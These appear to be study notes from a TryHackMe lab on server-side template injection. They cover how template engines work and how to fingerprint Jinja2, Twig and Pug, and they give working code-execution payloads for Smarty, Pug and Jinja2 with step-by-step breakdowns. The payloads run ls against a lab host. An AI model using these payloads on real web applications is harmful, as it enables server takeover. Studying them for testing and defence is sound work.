
### What is SSTI?

Server-Side Template Injection (SSTI) is a vulnerability that occurs when user input is unsafely incorporated into a server-side template, allowing attackers to inject and execute arbitrary code on the server. Template engines are commonly used in web applications to generate dynamic HTML by combining fixed templates with dynamic data. When these engines process user input without proper sanitization, they become susceptible to SSTI attacks.


![[Pasted image 20260312014416.png]]

### Template Engines

A template engine is like a machine that helps build web pages dynamically. Here's how it works in simple terms:

Imagine you're making a birthday card for a friend. You want to include their name, age, and a personalized message. Instead of writing a new card from scratch, you use a template with placeholders for the name, age, and message.

A template engine works similarly:

1. **Template**: The engine uses a pre-designed template with placeholders like {{ name }} for dynamic content.
2. **User Input**: The engine receives user input (like a name, age, or message) and stores it in a variable.
3. **Combination**: The engine combines the template with the user input, replacing the placeholders with the actual data.
4. **Output**: The engine generates a final, dynamic web page with the user's input inserted into the template.

![Template engine analogy](https://tryhackme-images.s3.amazonaws.com/user-uploads/645b19f5d5848d004ab9c9e2/room-content/645b19f5d5848d004ab9c9e2-1717984573585)

Template engines offer various functionalities that speed up the development process but can also introduce risks. Most template engines allow expressions to be used for simple calculations or logic operations within templates.  

In the context of SSTI, the template engine's ability to execute code is what makes it vulnerable to attacks. If user input is not properly sanitized, an attacker can inject malicious code, which the template engine will execute, leading to unintended consequences.

### Common Template Engines

Template engines are an integral part of modern web development, allowing developers to generate dynamic HTML content by combining templates with data. Here are some of the most commonly used template engines:

- **Jinja2**: Highly popular in Python applications, known for its expressiveness and powerful rendering capabilities.
- **Twig**: The default template engine for Symfony in PHP, Twig offers a robust environment with secure default settings.
- **Pug/Jade**: Known for its minimal and clean HTML templating syntax, Pug/Jade is popular among Node.js developers.

### How Template Engines Parse and Process Inputs

Template engines work by parsing template files, which contain static content mixed with special syntax for dynamic content. When rendering a template, the engine replaces the dynamic parts with actual data provided at runtime. For example:

```python
from jinja2 import Template

hello_template = Template("Hello, {{ name }}!")
output = hello_template.render(name="World")
print(output)
```

In this example, `{{ name }}` is a placeholder that gets replaced with the value `"World"` during rendering.

### Determining the Template Engine

Different template engines have distinct syntaxes and features, making them vulnerable to SSTI in various ways. Here are some examples of vulnerable template syntaxes:

**Jinja2/Twig**

Jinja2 and Twig are similar in syntax and behavior, making them somewhat challenging to distinguish from each other just by payload responses. However, you can detect their presence by testing their expression-handling capabilities. For example, using the vulnerable VM, if you use the payload {{7*'7'}} in Twig, the output would be 49.

![Output of the payload is 49](https://tryhackme-images.s3.amazonaws.com/user-uploads/645b19f5d5848d004ab9c9e2/room-content/645b19f5d5848d004ab9c9e2-1716692887811)

However, if you use the same payload in an application that uses Jinja2, the output would be 7777777

![Output of the payload is 7777777](https://tryhackme-images.s3.amazonaws.com/user-uploads/645b19f5d5848d004ab9c9e2/room-content/645b19f5d5848d004ab9c9e2-1716692888281)  

**Jade/Pug**

Pug, formerly known as Jade, uses a different syntax for handling expressions, which can be exploited to identify its usage. Pug/Jade evaluates JavaScript expressions within `#{}`. For example, using the payload #{7*7} would return 49.

![Output of the payload is 49](https://tryhackme-images.s3.amazonaws.com/user-uploads/645b19f5d5848d004ab9c9e2/room-content/645b19f5d5848d004ab9c9e2-1716692888719)  

Unlike Jinja2 or Twig, Pug/Jade directly allows JavaScript execution within its templates without the need for additional delimiters like {{ }}. For example:
![[Pasted image 20260312014532.png]]




---


# PHP - Smarty


Once you confirm that the site is vulnerable to SSTI via Smarty, you can craft a payload that uses PHP functions that execute system commands. One of the most common functions that do this is the `system()` function. Using the payload `{system("ls")}` is a direct and effective payload if Smarty's security settings allow PHP function execution.




![[Pasted image 20260312015124.png]]


---

# NodeJS - Pug


### Exploitation

Before crafting a payload, it is important to confirm if the application indeed uses Pug. 

Inject a basic Pug syntax to test for template processing, such as `#{7*7}`. If the application outputs 49, it confirms that Pug is processing the template.

![[Pasted image 20260312015621.png]]


Since Pug allows JavaScript interpolation, we can then use the payload `#{root.process.mainModule.require('child_process').spawnSync('ls').stdout}`

The above payload uses Node.js's core modules to execute system commands. Below is the breakdown:

- `root.process` accesses the global `process` object from Node.js within the Pug template.
- `mainModule.require('child_process')` dynamically requires the `child_process` module, bypassing potential restrictions that might prevent its regular inclusion.
- `spawnSync('ls')`: Executes the `ls` command synchronously.
- `.stdout`: Captures the standard output of the command, which includes the directory listing.

![[Pasted image 20260312020316.png]]


---


# Python - Jinja2


Jinja2 is a popular template engine for Python, renowned for its flexibility and performance. It is extensively used in web applications to render dynamic content, as it allows Python-like expressions to be embedded within HTML. While Jinja2 accelerates development and facilitates the separation of presentation from business logic, its powerful templating capabilities can also introduce significant security risks if not handled properly.


### Exploitation

Before crafting a payload, it's crucial to confirm that the application indeed uses Jinja2. For example, go to [http://ssti.thm:8002/jinja2/](http://ssti.thm:8002/jinja2/).

Inject a basic Jinja2 syntax like `{{7*7}}` to check for template processing. If the application returns 49, it indicates that Jinja2 is processing the template.

![Output is 49 using the above payload](https://tryhackme-images.s3.amazonaws.com/user-uploads/645b19f5d5848d004ab9c9e2/room-content/645b19f5d5848d004ab9c9e2-1716710076610)  

Once Jinja2's use is confirmed, we can the use the payload `{{"".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get("__builtins__").get("__import__")("subprocess").check_output("ls")}}`

Below is the breakdown of the above payload:

- `"".__class__.__mro__[1]` accesses the base `object` class, the superclass of all Python classes.
- `__subclasses__()`: Lists all subclasses of `object`, and `[157]` is typically the index for the `subprocess.Popen` class (this index may vary and should be checked in the target environment).  
    ![Classes dump using the above payload](https://tryhackme-images.s3.amazonaws.com/user-uploads/645b19f5d5848d004ab9c9e2/room-content/645b19f5d5848d004ab9c9e2-1716711942501)  
    ![second part of the screenshot above](https://tryhackme-images.s3.amazonaws.com/user-uploads/645b19f5d5848d004ab9c9e2/room-content/645b19f5d5848d004ab9c9e2-1716711942974)  
    
- The subsequent method chains dynamically import and use the `subprocess` module to execute the `ls` command, capturing its output.  
    ![directory contents using the ls command in the payload](https://tryhackme-images.s3.amazonaws.com/user-uploads/645b19f5d5848d004ab9c9e2/room-content/645b19f5d5848d004ab9c9e2-1716710077098)  
    

### Why check_output('ls -lah') Does Not Work

When you use `check_output('ls -lah')`, you're passing the entire command and its arguments as a single string. This is not the recommended way to use `check_output` because it does not parse the string into a command and separate arguments. Instead, it treats the whole string as a single command to execute, which it cannot resolve as a valid executable and thus fails to run.

This method of passing arguments can potentially lead to shell injection vulnerabilities if user-controlled strings are concatenated directly into the command string. By requiring commands and their arguments to be passed as a list, `check_output` minimizes this risk.

### Understanding check_output Usage

The `check_output` function is designed to enhance security by separating the command from its arguments, which helps to prevent shell injection attacks. Here's the general syntax:

```python
subprocess.check_output([command, arg1, arg2])
```

- **command**: A string that specifies the command to execute.
- **arg1, arg2, ...**: Additional arguments that should be passed to the command.

### Correct Usage of check_output

To properly execute the `ls` command with options using `check_output`, you should pass the command and its arguments as separate elements in a list:

```python
subprocess.check_output(['ls', '-lah'])
```

The list **['ls', '-lah']** contains the command `ls` and its argument `-lah`. The command is clearly separated from its arguments, which ensures that each part is correctly handled as intended. So the final payload will then be `{{"".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get("__builtins__").get("__import__")("subprocess").check_output(['ls', '-lah'])}}`

![[Pasted image 20260312021702.png]]


![[Pasted image 20260312022312.png]]

